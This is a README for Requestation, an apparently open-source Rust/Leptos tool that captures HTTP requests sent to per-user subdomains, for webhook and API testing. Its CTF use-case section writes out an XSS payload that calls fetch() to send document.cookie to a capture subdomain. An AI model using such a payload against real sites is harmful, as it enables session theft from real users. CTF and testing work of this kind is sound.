# Requestation

![Screenshots of the application](screen.png)

[![License](https://img.shields.io/badge/License-MIT-blue.svg) ](https://opensource.org/licenses/MIT)


A fullstack Rust web application for capturing and displaying HTTP requests sent to endpoints or subdomains. Perfect for webhook testing, API development, and request inspection.

## ✨ Features

- 🔀 **Flexible Capture**: Subdomain-based, path-based, or both modes
- 🔍 **Advanced Filtering**: Filter requests by method, path, headers, body, and more
- 📊 **Request Management**: View, download, and delete requests, configurable response
- 🔐 **Multi-Auth Support**: InDB username/password, or/and external providers: OIDC, LDAP, SAML
- 🛡️ **Rate Limiting**: Configurable global rate limiting to prevent abuse

## Tech Stack

- **Backend**: Rust + Axum
- **Frontend**: Rust + Leptos (compiled to WASM)
- **Database**: PostgreSQL or SQLite

## Prerequisites

- Rust (latest stable version)
- PostgreSQL or SQLite
- Trunk (for building the frontend): `cargo install trunk`
- wasm32-unknown-unknown target: `rustup target add wasm32-unknown-unknown`

## 🚀 Quick Start

### Using Make (Recommended)

```bash
# 1. Run backend (Terminal 1)
make run-backend

# 2. Run frontend (Terminal 2)
make run-frontend
```

### Using Docker Compose

```bash
# Start all services
docker compose up -d

# View logs
docker compose logs -f

# Stop services
docker compose down
```

## 📦 Manual Setup

### 1. Clone repo

### 2. Configure Application

```bash
# Copy example environment file
cp .env.example .env
cp config.example.toml config.toml

# Edit .env with your database credentials
# Edit config.toml for additional configuration
```

### 3. Build and Run Backend

```bash
# Run backend
cd backend
cargo run
```

The backend will start on `http://localhost:3000` (configurable in `config.toml`).

### 4. Build and Run Frontend

In a new terminal:

```bash
# Run frontend
cd frontend
trunk serve --open
```

The frontend will start on `http://localhost:8080` and open in your browser.

## ⚙️ Configuration

See [config.example.toml](config.example.toml) for all configuration options.

### Environment Variables

Configuration can be overridden using environment variables with the prefix `APP__`:

```bash
APP__SERVER__PORT=8080
APP__DATABASE__URL=postgres://user:pass@localhost/db
APP__AUTH__JWT_SECRET=my-secret
```

## Usage

### 1. Register/Login

- Navigate to the home page
- Click "Get Started" to register or "Login" to sign in

### 2. Create a Subdomain

- Once logged in, go to the dashboard
- Enter a subdomain name and click "Add"
- Your subdomain will be created and ready to receive requests

### 3. Send Requests

Send HTTP requests to your subdomain:

```bash
# Using subdomain routing
curl -X POST https://your-subdomain.myapp.com/test \
  -H "Content-Type: application/json" \
  -d '{"message": "Hello, World!"}'

curl -X POST http://your-subdomain.localhost:3000/test \
  -H "Content-Type: application/json" \
  -d '{"message": "Hello, World!"}'

# Using path routing
curl -X POST https://myapp.com/capture/your-subdomain \
  -H "Content-Type: application/json" \
  -d '{"message": "Hello, World!"}'

curl -X POST http://localhost:3000/capture/your-subdomain \
  -H "Content-Type: application/json" \
  -d '{"message": "Hello, World!"}'
```

### 4. View Requests

- Requests will appear in real-time on your dashboard
- Filter by subdomain, method, path, etc.
- View headers, body, cookies, and timestamps
- Download requests as JSON/YAML
- Delete individual or all requests

## 🎯 Use Case Example: CTF XSS Challenge

### Scenario

You're participating in a CTF and found an XSS vulnerability in a web application at `vulnerable-app.ctf.com`. The application reflects user input but you can't see the admin's session when they visit your payload. Use Requestation to capture the admin's cookies!

### Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                         CTF Challenge                            │
│                                                                  │
│  ┌──────────────────┐                                            │
│  │ Vulnerable App   │  ← Admin bot visits pages with XSS         │
│  │ vulnerable-app   │                                            │
│  │    .ctf.com      │                                            │
│  └────────┬─────────┘                                            │
│           │                                                      │
│           │ XSS Payload executes:                                │
│           │ fetch('https://happy-ocean.myapp.com/steal?' +       │
│           │       'cookie=' + document.cookie)                   │
│           │                                                      │
└───────────┼──────────────────────────────────────────────────────┘
            │
            │ HTTP Request with stolen cookie
            ▼
┌────────────────────────────────────────────────────────────────┐
│                    Requestation (myapp.com)                    │
│                                                                │
│  ┌──────────────────┐         ┌──────────────────┐             │
│  │   Subdomain      │         │    Dashboard     │             │
│  │ happy-ocean      │────────▶│  Real-time View  │             │
│  │  .myapp.com      │         │                  │             │
│  └──────────────────┘         │  Shows:          │             │
│                               │  - Cookie value  │             │
│                               │  - Timestamp     │             │
│                               │  - Headers       │             │
│                               │  - Full request  │             │
│                               └──────────────────┘             │
└────────────────────────────────────────────────────────────────┘
```

## API Endpoints

### Authentication
- `POST /api/auth/register` - Register a new user
- `POST /api/auth/login` - Login
- `GET /api/auth/me` - Get current user (requires auth)
- `DELETE /api/auth/delete` - Delete account (requires auth)

### Subdomains
- `GET /api/subdomains` - List user's subdomains (requires auth)
- `POST /api/subdomains` - Create subdomain (requires auth)
- `DELETE /api/subdomains/:id` - Delete subdomain (requires auth)
- `DELETE /api/subdomains/all` - Delete all subdomains (requires auth)

### Requests
- `GET /api/requests` - List requests with filters (requires auth)
- `DELETE /api/requests/:id` - Delete request (requires auth)
- `DELETE /api/requests/all` - Delete all requests (requires auth)
- `DELETE /api/requests/subdomain/:id` - Delete subdomain's requests (requires auth)

### Capture
- `ANY <subdomain>.myapp.com/*path` - Capture and store HTTP requests to any subdomain
- `ANY /capture/:subdomain/*path` - Path-based capture endpoint

### WebSocket
- `GET /api/ws` - WebSocket connection for real-time updates (requires auth)

## Architecture

### System Overview

```
┌─────────────┐         ┌──────────────┐         ┌────────────┐
│   Browser   │◄────────┤   Frontend   │◄────────┤  Trunk     │
│  (WASM)     │         │   (Leptos)   │         │  (Build)   │
└──────┬──────┘         └──────────────┘         └────────────┘
       │
       │ HTTP/WebSocket
       │
┌──────▼──────┐         ┌─────────────────┐         ┌────────────┐
│   Backend   │◄────────┤ PostgreSQL or   │◄────────┤ Migrations │
│   (Axum)    │         │     SQLite      │         │  (SQLx)    │
└─────────────┘         └─────────────────┘         └────────────┘
```

### Request Flow

1. **Capture Request**: HTTP request arrives at subdomain
2. **Store**: Request saved to PostgreSQL
3. **Broadcast**: WebSocket notification sent to connected clients
4. **Display**: Frontend updates UI in real-time

### Authentication Flow

```
User Login → Verify Credentials → Generate JWT → Set HTTP-only Cookie
                                                         ↓
                                            Protected Request
                                                         ↓
                                            Middleware verifies token
                                                         ↓
                                            User ID extracted
                                                         ↓
                                            Handler processes request
```

### Real-Time Updates

```
Client connects → /api/ws (authenticated)
                    ↓
              WebSocket established
                    ↓
         Subscribe to user's subdomains
                    ↓
    New request arrives → Broadcast to client
                    ↓
         Client updates UI reactively
```

## 🛡️ Security

### Implemented Security Features

- **Password Hashing**: Argon2 algorithm
- **JWT Authentication**: Secure token-based auth
- **HTTP-only Cookies**: XSS protection
- **CSRF Protection**: Double Submit Cookie pattern
- **SQL Injection Prevention**: SQLx parameterized queries
- **CORS Configuration**: Configurable allowed origins
- **Rate Limiting**: Per-subdomain limits
- **Request Size Limits**: Configurable (default 10MB)
- **Content Security Policy**: Configurable CSP headers
- **Security Headers**: X-Content-Type-Options, X-Frame-Options, X-XSS-Protection
- **User Data Isolation**: All queries filtered by user_id
- **Token Refresh**: JWT refresh mechanism

### Configuration

See [config.example.toml](config.example.toml) for configuration options.

## Development

### Running Tests

```bash
# All
cargo fmt --all

# Backend tests
cd backend
cargo test

# Frontend tests
cd frontend
cargo test
```

### Code Style

- Run `cargo fmt --all` before committing
- Run `cargo clippy --all-targets` to check for issues
